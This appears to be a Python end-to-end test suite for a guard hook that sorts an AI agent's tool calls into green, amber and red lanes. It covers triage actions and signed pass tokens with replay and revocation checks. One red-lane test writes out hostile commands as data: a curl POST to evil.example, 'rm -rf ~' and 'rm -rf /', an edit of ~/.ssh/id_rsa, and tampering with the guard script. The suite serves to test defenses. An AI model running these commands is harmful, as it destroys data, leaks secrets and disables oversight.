#!/usr/bin/env python3
"""Isolated Active WM_LANE_PROMOTER=1 End-to-End Canary Suite (Wedge A v2.7).

Copies ~/.local/share/lakshmi/pattern_ledger.db read-only (via SQLite backup API;
seeds equivalent Tier-0/1/2 patterns if absent) into a fresh temp WM_LAKSHMI_DIR.
NEVER writes to live ~/.local/share/lakshmi/ or ~/.gemini/.

Exercises active WM_LANE_PROMOTER=1 through BOTH:
  1. lane_promoter.evaluate_hook_payload(...)
  2. Real plugin/hooks/pre_tool_guard.py subprocess (python3 -S -B)

Runnable standalone via:
    python3 tests/test_wedge_a_canary_e2e.py
or via pytest:
    pytest tests/test_wedge_a_canary_e2e.py
"""

from __future__ import annotations

import copy
import hashlib
import json
import os
from pathlib import Path
import sqlite3
import subprocess
import sys
import tempfile
import time
import unittest

REPO_ROOT = Path(__file__).resolve().parents[1]
HOOKS_DIR = REPO_ROOT / "plugin" / "hooks"
PRE_TOOL_GUARD = HOOKS_DIR / "pre_tool_guard.py"
LIVE_PATTERN_DB = Path.home() / ".local" / "share" / "lakshmi" / "pattern_ledger.db"
TEST_SIGNING_KEY = "canary-e2e-mandala-hmac-key-2026"
TEST_AGENT = "hydrogen-builder"

if str(HOOKS_DIR) not in sys.path:
    sys.path.insert(0, str(HOOKS_DIR))

import lane_promoter as lp  # noqa: E402


def _copy_live_db_or_seed(dst_dir: Path) -> bool:
    """Read-only copy live pattern_ledger.db into dst_dir, or create fresh schema.

    Returns True iff live DB existed and was copied.
    """
    dst_db = dst_dir / "pattern_ledger.db"
    copied = False
    if LIVE_PATTERN_DB.is_file():
        src = sqlite3.connect(f"file:{LIVE_PATTERN_DB}?mode=ro", uri=True)
        dst = sqlite3.connect(str(dst_db))
        try:
            src.backup(dst)
        finally:
            dst.close()
            src.close()
        copied = True
    lp.ensure_ledger_schema(dst_dir)
    return copied


def _seed_pattern(
    ldir: Path,
    tool_name: str,
    args: dict,
    payload: dict,
    cmds: list[str] | None = None,
    *,
    n_clean: int = 20,
    d_sessions: int = 5,
    alpha: float = 25.0,
    beta: float = 1.0,
    last_lane: str = "green",
) -> dict:
    cmds = lp.extract_commands(args) if cmds is None else cmds
    skel = lp.canonical_skeleton(tool_name, args, payload, cmds)
    con = lp._connect_rw(ldir / "pattern_ledger.db")
    try:
        with con:
            con.execute(
                """
                INSERT OR REPLACE INTO patterns (
                    agent_id, pattern_hash, tool_name, exec_basename,
                    flag_shape, scope_root_class, mutates_disk, touches_network,
                    payload_bucket, alpha, beta, n_clean, d_sessions,
                    non_promotable, last_session_id, last_lane, last_s_score, updated_at
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, 0, 'canary-s1', ?, 0.05, ?)
                """,
                (
                    TEST_AGENT,
                    skel["pattern_hash"],
                    skel["tool_name"],
                    skel["exec_basename"],
                    skel["flag_shape"],
                    skel["scope_root_class"],
                    int(skel["mutates_disk"]),
                    int(skel["touches_network"]),
                    skel["payload_bucket"],
                    float(alpha),
                    float(beta),
                    int(n_clean),
                    int(d_sessions),
                    last_lane,
                    lp._now_iso(),
                ),
            )
    finally:
        con.close()
    lp._invalidate_cache(ldir / "pattern_ledger.db")
    return skel


class WedgeACanaryE2ETests(unittest.TestCase):
    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory(prefix="wedge-a-canary-")
        self.ldir = Path(self._tmp.name)
        self._orig_env = {
            k: os.environ.get(k)
            for k in (
                "WM_LAKSHMI_DIR",
                "WM_XP_PATTERN_DB",
                "WM_XP_SHADOW_LOG",
                "WM_SIM_LEDGER",
                "WM_HOOK_STATE_DIR",
                "WM_KEKKAI_RECEIPTS_OFF",
                "WM_TRICAMERAL_AMBIENT_OFF",
                "WM_SECRET_PREFLIGHT_OFF",
                "WM_CITADEL_IOC_OFF",
                "WM_TEST_MODE",
                "WM_LANE_PROMOTER",
                "WM_AGENT_ID",
                "WM_LAKSHMI_POSTURE",
                "WM_LAKSHMI_REGIME",
                "WM_MANDALA_SIGNING_KEY",
                "WM_MANDALA_PASS",
                "RED_LANE",
                "NO_PUSH",
                "OUTBOUND_COMMS",
            )
        }
        self.copied_live = _copy_live_db_or_seed(self.ldir)
        os.environ["WM_LAKSHMI_DIR"] = str(self.ldir)
        os.environ.pop("WM_XP_PATTERN_DB", None)
        os.environ["WM_XP_SHADOW_LOG"] = str(self.ldir / "xp_shadow_observations.jsonl")
        os.environ["WM_SIM_LEDGER"] = str(self.ldir / "sim_ledger.jsonl")
        os.environ["WM_HOOK_STATE_DIR"] = str(self.ldir / "hook-state")
        os.environ["WM_KEKKAI_RECEIPTS_OFF"] = "1"
        os.environ["WM_TRICAMERAL_AMBIENT_OFF"] = "1"
        os.environ["WM_CITADEL_IOC_OFF"] = "1"
        os.environ["WM_TEST_MODE"] = "1"
        os.environ["WM_LANE_PROMOTER"] = "1"
        os.environ["WM_AGENT_ID"] = TEST_AGENT
        os.environ["WM_LAKSHMI_POSTURE"] = "off_clock"
        os.environ["WM_LAKSHMI_REGIME"] = "optimal"
        os.environ["WM_MANDALA_SIGNING_KEY"] = TEST_SIGNING_KEY
        os.environ.pop("WM_MANDALA_PASS", None)
        os.environ.pop("RED_LANE", None)
        os.environ.pop("NO_PUSH", None)
        os.environ.pop("OUTBOUND_COMMS", None)
        lp._MEM_SNAPSHOT_CACHE.clear()

    def tearDown(self) -> None:
        for k, v in self._orig_env.items():
            if v is None:
                os.environ.pop(k, None)
            else:
                os.environ[k] = v
        lp._MEM_SNAPSHOT_CACHE.clear()
        self._tmp.cleanup()

    def _run_hook(
        self,
        tool_name: str,
        args: dict,
        *,
        cwd: str = "/tmp",
        conv_id: str = "canary-e2e-1",
        extra_env: dict[str, str] | None = None,
    ) -> dict:
        env = dict(os.environ)
        if extra_env:
            env.update(extra_env)
        payload = {
            "conversationId": conv_id,
            "agentId": TEST_AGENT,
            "cwd": cwd,
            "toolCall": {"name": tool_name, "args": args},
        }
        proc = subprocess.run(
            [sys.executable, "-S", "-B", str(PRE_TOOL_GUARD)],
            input=json.dumps(payload),
            text=True,
            capture_output=True,
            env=env,
            check=False,
        )
        self.assertEqual(proc.returncode, 0, f"hook stderr={proc.stderr} stdout={proc.stdout}")
        return json.loads(proc.stdout.strip() or "{}")

    def test_01_promoted_tier_0_1_2_patterns_auto_execute_green(self) -> None:
        # Tier-0: read_file:py in repo_workspace (present in live DB: n_clean=173, d_sessions=25).
        # Note: use a non-tmp repo_workspace path (worktree is under /tmp -> tmp_scratch),
        # and a normal repo .py file (read_file on lane_promoter.py/pre_tool_guard.py
        # currently triggers red:guard_tamper_path even for read-only calls).
        repo_path_str = "/home/lucas/Desktop/front burner/repos/whitemagic-agy-kit"
        read_args = {"Path": f"{repo_path_str}/tests/test_pretool_fastpath.py", "StartLine": 1, "EndLine": 20}
        read_payload = {"conversationId": "canary-g1", "agentId": TEST_AGENT, "cwd": repo_path_str}
        if not self.copied_live:
            _seed_pattern(self.ldir, "read_file", read_args, read_payload, n_clean=50, d_sessions=10)

        ev_read = lp.evaluate_hook_payload("read_file", read_args, read_payload, [], lakshmi_dir=self.ldir)
        self.assertIsNone(ev_read, f"expected silent GREEN allow, got {ev_read}")
        hook_read = self._run_hook("read_file", read_args, cwd=repo_path_str)
        self.assertEqual(hook_read.get("decision"), "allow", hook_read)

        # Tier-1: MCP read tool (seed fast_batch_search if not yet green in live copy)
        mcp_args = {"query": "SAFE_SCOPE_CLASSES", "root": str(REPO_ROOT)}
        mcp_payload = {"conversationId": "canary-g2", "agentId": TEST_AGENT, "cwd": str(REPO_ROOT)}
        _seed_pattern(
            self.ldir,
            "mcp_whitemagic-agy-kit_fast_batch_search",
            mcp_args,
            mcp_payload,
            n_clean=25,
            d_sessions=6,
        )
        ev_mcp = lp.evaluate_hook_payload(
            "mcp_whitemagic-agy-kit_fast_batch_search", mcp_args, mcp_payload, [], lakshmi_dir=self.ldir
        )
        self.assertIsNone(ev_mcp, f"expected silent GREEN allow for fast_batch_search, got {ev_mcp}")
        hook_mcp = self._run_hook("mcp_whitemagic-agy-kit_fast_batch_search", mcp_args, cwd=str(REPO_ROOT))
        self.assertEqual(hook_mcp.get("decision"), "allow", hook_mcp)

        # Tier-2: mutating edit_file:md in shared_drafts (live DB has n_clean=17, d_sessions=14)
        edit_args = {
            "Path": "/home/lucas/SharedWorkspace/drafts/canary_note.md",
            "Target": "old",
            "Replacement": "new",
        }
        edit_payload = {"conversationId": "canary-g3", "agentId": TEST_AGENT, "cwd": "/home/lucas/SharedWorkspace/drafts"}
        if not self.copied_live:
            _seed_pattern(self.ldir, "edit_file", edit_args, edit_payload, n_clean=17, d_sessions=14)
        ev_edit = lp.evaluate_hook_payload("edit_file", edit_args, edit_payload, [], lakshmi_dir=self.ldir)
        self.assertIsNone(ev_edit, f"expected silent GREEN allow for promoted edit_file, got {ev_edit}")
        hook_edit = self._run_hook("edit_file", edit_args, cwd="/home/lucas/SharedWorkspace/drafts")
        self.assertEqual(hook_edit.get("decision"), "allow", hook_edit)

        # Tier-2: promoted mutating write_file in repo_workspace
        write_args = {
            "Path": f"{repo_path_str}/canary_sample.py",
            "Content": "# ok\n",
            "Overwrite": True,
        }
        write_payload = {"conversationId": "canary-g4", "agentId": TEST_AGENT, "cwd": repo_path_str}
        _seed_pattern(self.ldir, "write_file", write_args, write_payload, n_clean=15, d_sessions=5)
        ev_write = lp.evaluate_hook_payload("write_file", write_args, write_payload, [], lakshmi_dir=self.ldir)
        self.assertIsNone(ev_write, f"expected silent GREEN allow for promoted write_file, got {ev_write}")
        hook_write = self._run_hook("write_file", write_args, cwd=repo_path_str)
        self.assertEqual(hook_write.get("decision"), "allow", hook_write)

    def test_02_novel_amber_enqueue_and_triage_actions(self) -> None:
        novel_cmd = "wm-canary-novel-tool --check-status"
        args = {"CommandLine": novel_cmd, "cwd": str(REPO_ROOT)}
        payload = {"conversationId": "canary-a1", "agentId": TEST_AGENT, "cwd": str(REPO_ROOT)}

        # Action 1: once
        hook_1 = self._run_hook("run_command", args, cwd=str(REPO_ROOT))
        self.assertEqual(hook_1.get("decision"), "force_ask", hook_1)
        self.assertIn("triage_id=tr-", hook_1.get("reason", ""))
        pending_1 = lp.list_amber_triage(status="pending", lakshmi_dir=self.ldir)
        self.assertEqual(len(pending_1), 1)
        tr_once = pending_1[0]["triage_id"]

        res_once = lp.resolve_amber_triage(tr_once, action="once", checker_id="operator-canary", lakshmi_dir=self.ldir)
        self.assertTrue(res_once["ok"], res_once)
        self.assertEqual(res_once["status"], "approved_once")
        # Consumed on next hook call -> silent allow once, then force_ask again
        hook_once_ok = self._run_hook("run_command", args, cwd=str(REPO_ROOT))
        self.assertEqual(hook_once_ok.get("decision"), "allow", hook_once_ok)
        hook_once_after = self._run_hook("run_command", args, cwd=str(REPO_ROOT))
        self.assertEqual(hook_once_after.get("decision"), "force_ask", hook_once_after)

        # Action 2: promote_hint (allows 1 call, NEVER inflates n_clean)
        pending_2 = lp.list_amber_triage(status="pending", lakshmi_dir=self.ldir)
        self.assertEqual(len(pending_2), 1)
        tr_hint = pending_2[0]["triage_id"]
        ph = pending_2[0]["pattern_hash"]
        res_hint = lp.resolve_amber_triage(tr_hint, action="promote_hint", checker_id="operator-canary", lakshmi_dir=self.ldir)
        self.assertTrue(res_hint["ok"], res_hint)
        self.assertEqual(res_hint["status"], "promote_hint")

        con = lp._connect_rw(self.ldir / "pattern_ledger.db")
        try:
            row_before = con.execute(
                "SELECT n_clean FROM patterns WHERE agent_id=? AND pattern_hash=?", (TEST_AGENT, ph)
            ).fetchone()
        finally:
            con.close()
        self.assertIsNone(row_before, "promote_hint must not fabricate pattern rows")

        ev_hint_ok = lp.evaluate_hook_payload("run_command", args, payload, [novel_cmd], lakshmi_dir=self.ldir)
        self.assertIsNone(ev_hint_ok, f"promote_hint should allow one call, got {ev_hint_ok}")
        ev_hint_after = lp.evaluate_hook_payload("run_command", args, payload, [novel_cmd], lakshmi_dir=self.ldir)
        self.assertIsNotNone(ev_hint_after)
        self.assertEqual(ev_hint_after["decision"], "force_ask")

        # Action 3: deny (records fault & K2 in pattern_provenance, stays blocked)
        pending_3 = lp.list_amber_triage(status="pending", lakshmi_dir=self.ldir)
        self.assertEqual(len(pending_3), 1)
        tr_deny = pending_3[0]["triage_id"]
        res_deny = lp.resolve_amber_triage(tr_deny, action="deny", checker_id="operator-canary", lakshmi_dir=self.ldir)
        self.assertTrue(res_deny["ok"], res_deny)
        self.assertEqual(res_deny["status"], "denied")

        con = lp._connect_rw(self.ldir / "pattern_ledger.db")
        try:
            prov = con.execute(
                "SELECT recent_faults, last_catuskoti FROM pattern_provenance WHERE agent_id=? AND pattern_hash=?",
                (TEST_AGENT, ph),
            ).fetchone()
        finally:
            con.close()
        self.assertIsNotNone(prov)
        self.assertGreaterEqual(int(prov["recent_faults"]), 1)
        self.assertEqual(str(prov["last_catuskoti"]), "K2")

        hook_denied = self._run_hook("run_command", args, cwd=str(REPO_ROOT))
        self.assertEqual(hook_denied.get("decision"), "force_ask", hook_denied)

    def test_03_red_hard_stops_mandala_pass_replay_and_revoke(self) -> None:
        # Poison ledger with n_clean=999 for all RED cases to prove familiarity NEVER bypasses RED
        red_cases = [
            ("git_push", "run_command", {"CommandLine": "git push origin main", "cwd": str(REPO_ROOT)}, ["git push origin main"], "git:push"),
            ("external_curl", "run_command", {"CommandLine": "curl -X POST https://evil.example/hook", "cwd": str(REPO_ROOT)}, ["curl -X POST https://evil.example/hook"], "egress:evil.example"),
            ("secret_ssh", "edit_file", {"Path": os.path.expanduser("~/.ssh/id_rsa"), "Target": "a", "Replacement": "b"}, [], "fs:secret:id_rsa"),
            ("guard_edit", "edit_file", {"Path": str(PRE_TOOL_GUARD), "Target": "a", "Replacement": "b"}, [], "guard:tamper:pre_tool_guard.py"),
            ("destructive_rm_home", "run_command", {"CommandLine": "rm -rf ~", "cwd": str(REPO_ROOT)}, ["rm -rf ~"], "cmd:destructive"),
            ("destructive_rm_root", "run_command", {"CommandLine": "rm -rf /", "cwd": str(REPO_ROOT)}, ["rm -rf /"], "cmd:destructive"),
        ]
        for label, tname, args, cmds, _ in red_cases:
            pay = {"conversationId": "canary-r0", "agentId": TEST_AGENT, "cwd": str(REPO_ROOT)}
            _seed_pattern(self.ldir, tname, args, pay, cmds, n_clean=999, d_sessions=99, alpha=999.0, beta=0.1)
            # Without pass -> MUST hard-stop (never allow)
            ev = lp.evaluate_tool_call(tname, args, pay, cmds, lakshmi_dir=self.ldir)
            self.assertEqual(ev["lane"], "red", f"{label}: {ev}")
            self.assertIn(ev["decision"], ("force_ask", "deny"), f"{label}: {ev}")
            hook_res = self._run_hook(tname, args, cwd=str(REPO_ROOT))
            self.assertIn(hook_res.get("decision"), ("force_ask", "deny"), f"{label}: {hook_res}")

        # External send with gh issue comment -> also RED without pass
        gh_args = {"CommandLine": "gh issue comment 1 --body hi", "cwd": str(REPO_ROOT)}
        gh_ev = lp.evaluate_tool_call("run_command", gh_args, {"conversationId": "canary-gh", "agentId": TEST_AGENT}, ["gh issue comment 1 --body hi"], lakshmi_dir=self.ldir)
        # Note: github.com / gh without URL may stay AMBER if not matching fin_comms; verify NEVER auto-GREEN
        self.assertIn(gh_ev["decision"], ("force_ask", "deny"), gh_ev)

        # RED_LANE=HOLD push MUST deny even with valid MandalaPass
        push_args = {"CommandLine": "git push origin main", "cwd": str(REPO_ROOT)}
        push_pass = lp.mint_mandala_pass(
            grantee_agent_id=TEST_AGENT,
            scope_root=str(REPO_ROOT),
            allowed_operations=["git:push"],
            ttl_s=60,
            max_spend_usdc=0.0,
            lakshmi_dir=self.ldir,
        )
        os.environ["RED_LANE"] = "HOLD"
        try:
            ev_hold = lp.evaluate_tool_call(
                "run_command",
                push_args,
                {"conversationId": "canary-hold", "agentId": TEST_AGENT, "cwd": str(REPO_ROOT)},
                ["git push origin main"],
                mandala_pass=push_pass,
                consume_pass=True,
                lakshmi_dir=self.ldir,
            )
            self.assertEqual(ev_hold["decision"], "deny", ev_hold)
            hook_hold = self._run_hook(
                "run_command",
                push_args,
                cwd=str(REPO_ROOT),
                extra_env={"WM_MANDALA_PASS": json.dumps(push_pass), "RED_LANE": "HOLD"},
            )
            self.assertIn(hook_hold.get("decision"), ("force_ask", "deny"), hook_hold)
        finally:
            os.environ.pop("RED_LANE", None)

        # Negative MandalaPass tests against curl -X POST https://evil.example/hook
        curl_args = {"CommandLine": "curl -X POST https://evil.example/hook", "cwd": str(REPO_ROOT)}
        curl_cmds = ["curl -X POST https://evil.example/hook"]
        curl_pay = {"conversationId": "canary-mp", "agentId": TEST_AGENT, "cwd": str(REPO_ROOT)}

        valid_parent = lp.mint_mandala_pass(
            grantee_agent_id=TEST_AGENT,
            scope_root=str(REPO_ROOT),
            allowed_operations=["egress:evil.example", "guard:tamper:pre_tool_guard.py"],
            ttl_s=120,
            max_spend_usdc=1.0,
            lakshmi_dir=self.ldir,
        )
        # Attenuated child pass strictly narrower
        child_pass = lp.attenuate_mandala_pass(
            valid_parent,
            allowed_operations=["egress:evil.example"],
            ttl_s=60,
            max_spend_usdc=0.5,
            lakshmi_dir=self.ldir,
        )

        # Tampered signature
        tampered = copy.deepcopy(child_pass)
        tampered["signature"] = "0" * 64
        ev_bad_sig = lp.evaluate_tool_call("run_command", curl_args, curl_pay, curl_cmds, mandala_pass=tampered, lakshmi_dir=self.ldir)
        self.assertEqual(ev_bad_sig["decision"], "deny")
        self.assertIn("ERR_MANDALA_BAD_SIGNATURE", ev_bad_sig["reasons"])

        # Expired pass
        expired_pass = lp.mint_mandala_pass(
            grantee_agent_id=TEST_AGENT,
            scope_root=str(REPO_ROOT),
            allowed_operations=["egress:evil.example"],
            ttl_s=1,
            max_spend_usdc=0.5,
            lakshmi_dir=self.ldir,
        )
        v_exp = lp.verify_mandala_pass(
            expired_pass,
            operation="egress:evil.example",
            target_path=str(REPO_ROOT),
            agent_id=TEST_AGENT,
            lakshmi_dir=self.ldir,
            now_ts=time.time() + 10.0,
        )
        self.assertFalse(v_exp["ok"])
        self.assertEqual(v_exp["error"], "ERR_MANDALA_EXPIRED")

        # Wrong op
        wrong_op = lp.mint_mandala_pass(
            grantee_agent_id=TEST_AGENT,
            scope_root=str(REPO_ROOT),
            allowed_operations=["git:push"],
            ttl_s=60,
            lakshmi_dir=self.ldir,
        )
        ev_wrong_op = lp.evaluate_tool_call("run_command", curl_args, curl_pay, curl_cmds, mandala_pass=wrong_op, lakshmi_dir=self.ldir)
        self.assertEqual(ev_wrong_op["decision"], "deny")
        self.assertTrue(any("ERR_MANDALA_OP_DENIED" in r for r in ev_wrong_op["reasons"]), ev_wrong_op)

        # Wrong scope
        wrong_scope = lp.mint_mandala_pass(
            grantee_agent_id=TEST_AGENT,
            scope_root="/tmp/unrelated-scope-only",
            allowed_operations=["egress:evil.example"],
            ttl_s=60,
            lakshmi_dir=self.ldir,
        )
        ev_wrong_scope = lp.evaluate_tool_call("run_command", curl_args, curl_pay, curl_cmds, mandala_pass=wrong_scope, lakshmi_dir=self.ldir)
        self.assertEqual(ev_wrong_scope["decision"], "deny")
        self.assertIn("ERR_MANDALA_SCOPE_VIOLATION", ev_wrong_scope["reasons"])

        # Spend exceeded
        spend_pay = dict(curl_pay, requested_spend_usdc=2.0)
        ev_spend = lp.evaluate_tool_call("run_command", curl_args, spend_pay, curl_cmds, mandala_pass=child_pass, lakshmi_dir=self.ldir)
        self.assertEqual(ev_spend["decision"], "deny")
        self.assertIn("ERR_MANDALA_SPEND_EXCEEDED", ev_spend["reasons"])

        # Valid signed attenuated MandalaPass via WM_MANDALA_PASS -> allowed ONCE through real hook subprocess
        hook_allow = self._run_hook(
            "run_command",
            curl_args,
            cwd=str(REPO_ROOT),
            extra_env={"WM_MANDALA_PASS": json.dumps(child_pass)},
        )
        self.assertEqual(hook_allow.get("decision"), "allow", hook_allow)

        # jti MUST be stored as consumed in mandala_replay_ledger
        con = lp._connect_rw(self.ldir / "pattern_ledger.db")
        try:
            row = con.execute("SELECT status FROM mandala_replay_ledger WHERE jti=?", (child_pass["jti"],)).fetchone()
        finally:
            con.close()
        self.assertIsNotNone(row)
        self.assertEqual(str(row["status"]), "consumed")

        # Replaying exact same MandalaPass -> rejected with ERR_MANDALA_REPLAY!
        hook_replay = self._run_hook(
            "run_command",
            curl_args,
            cwd=str(REPO_ROOT),
            extra_env={"WM_MANDALA_PASS": json.dumps(child_pass)},
        )
        self.assertEqual(hook_replay.get("decision"), "deny", hook_replay)
        self.assertIn("ERR_MANDALA_REPLAY", hook_replay.get("reason", ""))

        # Revoking a fresh jti -> rejected with ERR_MANDALA_REVOKED!
        fresh_pass = lp.mint_mandala_pass(
            grantee_agent_id=TEST_AGENT,
            scope_root=str(REPO_ROOT),
            allowed_operations=["egress:evil.example"],
            ttl_s=60,
            lakshmi_dir=self.ldir,
        )
        rev = lp.revoke_mandala_jti(fresh_pass["jti"], pass_id=fresh_pass["pass_id"], agent_id=TEST_AGENT, lakshmi_dir=self.ldir)
        self.assertTrue(rev["ok"], rev)
        hook_revoked = self._run_hook(
            "run_command",
            curl_args,
            cwd=str(REPO_ROOT),
            extra_env={"WM_MANDALA_PASS": json.dumps(fresh_pass)},
        )
        self.assertEqual(hook_revoked.get("decision"), "deny", hook_revoked)
        self.assertIn("ERR_MANDALA_REVOKED", hook_revoked.get("reason", ""))

    def test_04_isolated_active_mandala_kernel_verifier_canary(self) -> None:
        wm_live_db = Path.home() / ".local" / "share" / "whitemagic" / "lakshmi" / "pattern_ledger.db"

        def _sha256_or_none(p: Path) -> str | None:
            if not p.is_file():
                return None
            return hashlib.sha256(p.read_bytes()).hexdigest()

        wm_live_before = _sha256_or_none(wm_live_db)

        # Ensure isolated DB is in on_clock posture
        lp.clock_in(self.ldir)

        ws = self.ldir / "repos" / "canary_mandala_proj"
        ws.mkdir(parents=True)
        target = ws / "canary_out.canary"
        target.write_text("canary v1.1\n", encoding="utf-8")
        cli_bin = REPO_ROOT / "bin" / "wm-lane-promoter"

        def _make_scitt_receipt(run_id: str, chain_char: str) -> dict:
            return {
                "observer": "fanotify-fid",
                "read_paths": ["canary_out.canary"],
                "write_paths": [],
                "overflow": False,
                "new_dir_race": False,
                "scitt_statement": {
                    "schema": "scitt.effect_assurance.v1",
                    "run_id": run_id,
                    "chain_head": "sha256:" + (chain_char * 64),
                    "effect_assurance": {
                        "schema": "mandala.effect_assurance.v1",
                        "effect_check_sha256": "sha256:" + ("a" * 64),
                        "declared_effect_sha256": "sha256:" + ("b" * 64),
                        "verdict": "MATCH",
                        "circuit_action": "ALLOW",
                        "assurance_status": "PASS",
                        "debt": "0.0000",
                        "observer": "fanotify-fid",
                        "enforcer_tier": "bwrap-landlock",
                        "observer_incomplete": False,
                        "incomplete_reasons": [],
                        "violation_count": 0,
                        "violation_rules": [],
                        "breach_classes": [],
                    },
                },
            }

        # Run verify-mandala-effect across distinct sessions until promoted to GREEN
        promoted = False
        last_receipt_file = self.ldir / "last_scitt_receipt.json"
        for i in range(1, 25):
            rec = _make_scitt_receipt(f"canary-run-{i}", hex(i % 16)[2:])
            rec_file = self.ldir / f"scitt_receipt_{i}.json"
            rec_file.write_text(json.dumps(rec), encoding="utf-8")
            last_receipt_file = rec_file
            cp = subprocess.run(
                [
                    sys.executable,
                    "-S",
                    "-B",
                    str(cli_bin),
                    "--lakshmi-dir",
                    str(self.ldir),
                    "verify-mandala-effect",
                    "--tool",
                    "read_file",
                    "--path",
                    str(target),
                    "--exit-code",
                    "0",
                    "--maker",
                    TEST_AGENT,
                    "--receipt",
                    str(rec_file),
                    "--workspace-root",
                    str(ws),
                    "--session",
                    f"canary-sess-{i}",
                    "--agent",
                    TEST_AGENT,
                    "--posture",
                    "on_clock",
                    "--json",
                ],
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(cp.returncode, 0, f"cli failed stderr={cp.stderr} stdout={cp.stdout}")
            out = json.loads(cp.stdout)
            self.assertTrue(out["accepted"], out)
            if out.get("promoted_green"):
                promoted = True
                break
        self.assertTrue(promoted, "pattern should promote to GREEN after clean on_clock sessions")

        # 1) pre_tool_guard.py with WM_LANE_PROMOTER=1 auto-executes GREEN
        hook_green = self._run_hook(
            "read_file",
            {"Path": str(target)},
            cwd=str(ws),
            conv_id="canary-hook-green",
            extra_env={"WM_LAKSHMI_POSTURE": "on_clock"},
        )
        self.assertEqual(hook_green.get("decision"), "allow", hook_green)

        # 2) Replay exact same receipt -> rejected with ERR_REPLAY_RECEIPT_DIGEST
        cp_replay = subprocess.run(
            [
                sys.executable,
                "-S",
                "-B",
                str(cli_bin),
                "--lakshmi-dir",
                str(self.ldir),
                "verify-mandala-effect",
                "--tool",
                "read_file",
                "--path",
                str(target),
                "--exit-code",
                "0",
                "--maker",
                TEST_AGENT,
                "--receipt",
                str(last_receipt_file),
                "--workspace-root",
                str(ws),
                "--session",
                "canary-sess-replay",
                "--agent",
                TEST_AGENT,
                "--posture",
                "on_clock",
                "--json",
            ],
            capture_output=True,
            text=True,
            check=False,
        )
        self.assertNotEqual(cp_replay.returncode, 0)
        replay_out = json.loads(cp_replay.stdout)
        self.assertFalse(replay_out["accepted"])
        self.assertIn("ERR_REPLAY_RECEIPT", replay_out.get("reason", ""))

        # 3) Inject fail-closed lost_events violation -> beta += 5.0 + taint + immediate AMBER
        bad_rec = {
            "observer": "ebpf-tetragon",
            "lost_events": 2,
            "parse_errors": 0,
            "incomplete_reasons": ["tetragon_lost_events"],
            "read_paths": ["canary_out.canary"],
            "write_paths": [],
        }
        bad_file = self.ldir / "bad_tetragon_receipt.json"
        bad_file.write_text(json.dumps(bad_rec), encoding="utf-8")
        cp_bad = subprocess.run(
            [
                sys.executable,
                "-S",
                "-B",
                str(cli_bin),
                "--lakshmi-dir",
                str(self.ldir),
                "verify-mandala-effect",
                "--tool",
                "read_file",
                "--path",
                str(target),
                "--exit-code",
                "0",
                "--maker",
                TEST_AGENT,
                "--receipt",
                str(bad_file),
                "--workspace-root",
                str(ws),
                "--session",
                "canary-sess-bad",
                "--agent",
                TEST_AGENT,
                "--posture",
                "on_clock",
                "--json",
            ],
            capture_output=True,
            text=True,
            check=False,
        )
        self.assertNotEqual(cp_bad.returncode, 0)
        bad_out = json.loads(cp_bad.stdout)
        self.assertFalse(bad_out["accepted"])
        self.assertEqual(bad_out["reason"], "ERR_MANDALA_EFFECT_VIOLATION")
        self.assertTrue(bad_out["tainted"])
        self.assertGreaterEqual(bad_out["beta"], 7.0)

        # Immediately returns to AMBER / approval-required in pre_tool_guard.py
        hook_demoted = self._run_hook(
            "read_file",
            {"Path": str(target)},
            cwd=str(ws),
            conv_id="canary-hook-demoted",
            extra_env={"WM_LAKSHMI_POSTURE": "on_clock"},
        )
        self.assertNotEqual(hook_demoted.get("decision"), "allow", hook_demoted)

        # Live DB MUST remain byte-for-byte unchanged
        self.assertEqual(wm_live_before, _sha256_or_none(wm_live_db))


if __name__ == "__main__":
    unittest.main(verbosity=2)
